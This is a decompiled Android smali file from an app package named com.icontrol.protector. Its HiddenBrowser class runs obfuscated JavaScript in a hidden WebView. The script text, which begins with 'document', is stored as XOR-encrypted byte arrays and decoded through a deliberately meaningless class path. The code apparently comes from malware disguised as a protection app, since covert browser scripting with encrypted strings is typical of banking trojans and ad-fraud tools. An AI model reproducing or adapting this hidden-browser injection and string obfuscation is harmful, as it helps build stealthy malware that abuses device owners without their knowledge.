.class Lcom/icontrol/protector/HiddenBrowser$c;
.super Ljava/lang/Object;
.source "SourceFile"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/icontrol/protector/HiddenBrowser;->o([Ljava/lang/String;Landroid/content/Context;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic e:Ljava/lang/String;

.field final synthetic f:Lcom/icontrol/protector/HiddenBrowser;


# direct methods
.method constructor <init>(Lcom/icontrol/protector/HiddenBrowser;Ljava/lang/String;)V
    .locals 0

    iput-object p1, p0, Lcom/icontrol/protector/HiddenBrowser$c;->f:Lcom/icontrol/protector/HiddenBrowser;

    iput-object p2, p0, Lcom/icontrol/protector/HiddenBrowser$c;->e:Ljava/lang/String;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 5

    :try_start_0
    iget-object v0, p0, Lcom/icontrol/protector/HiddenBrowser$c;->f:Lcom/icontrol/protector/HiddenBrowser;

    invoke-static {v0}, Lcom/icontrol/protector/HiddenBrowser;->d(Lcom/icontrol/protector/HiddenBrowser;)Landroid/webkit/WebView;

    move-result-object v0

    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    const/16 v2, 0x20

    new-array v2, v2, [B

    fill-array-data v2, :array_0

    const/16 v3, 0x8

    new-array v4, v3, [B

    fill-array-data v4, :array_1

    invoke-static {v2, v4}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object v2, p0, Lcom/icontrol/protector/HiddenBrowser$c;->e:Ljava/lang/String;

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/4 v2, 0x2

    new-array v2, v2, [B

    fill-array-data v2, :array_2

    new-array v3, v3, [B

    fill-array-data v3, :array_3

    invoke-static {v2, v3}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    const/4 v2, 0x0

    invoke-virtual {v0, v1, v2}, Landroid/webkit/WebView;->evaluateJavascript(Ljava/lang/String;Landroid/webkit/ValueCallback;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    :catch_0
    return-void

    :array_0
    .array-data 1
        0x14t
        0x14t
        -0x3et
        0x53t
        0x59t
        -0x6bt
        0x74t
        -0x5t
        0x5et
        0x1at
        -0x3et
        0x52t
        0x5dt
        -0x7at
        0x7ft
        -0x36t
        0x1ct
        0x1et
        -0x34t
        0x43t
        0x5at
        -0x7ct
        0x34t
        -0x7t
        0x11t
        0x17t
        -0x2ct
        0x43t
        0x14t
        -0x33t
        0x3at
        -0x58t
    .end array-data

    :array_1
    .array-data 1
        0x70t
        0x7bt
        -0x5ft
        0x26t
        0x34t
        -0x10t
        0x1at
        -0x71t
    .end array-data

    :array_2
    .array-data 1
        -0x51t
        -0x68t
    .end array-data

    nop

    :array_3
    .array-data 1
        -0x78t
        -0x5dt
        0x5at
        0x53t
        0x22t
        -0x50t
        0x25t
        0x4ct
    .end array-data
.end method
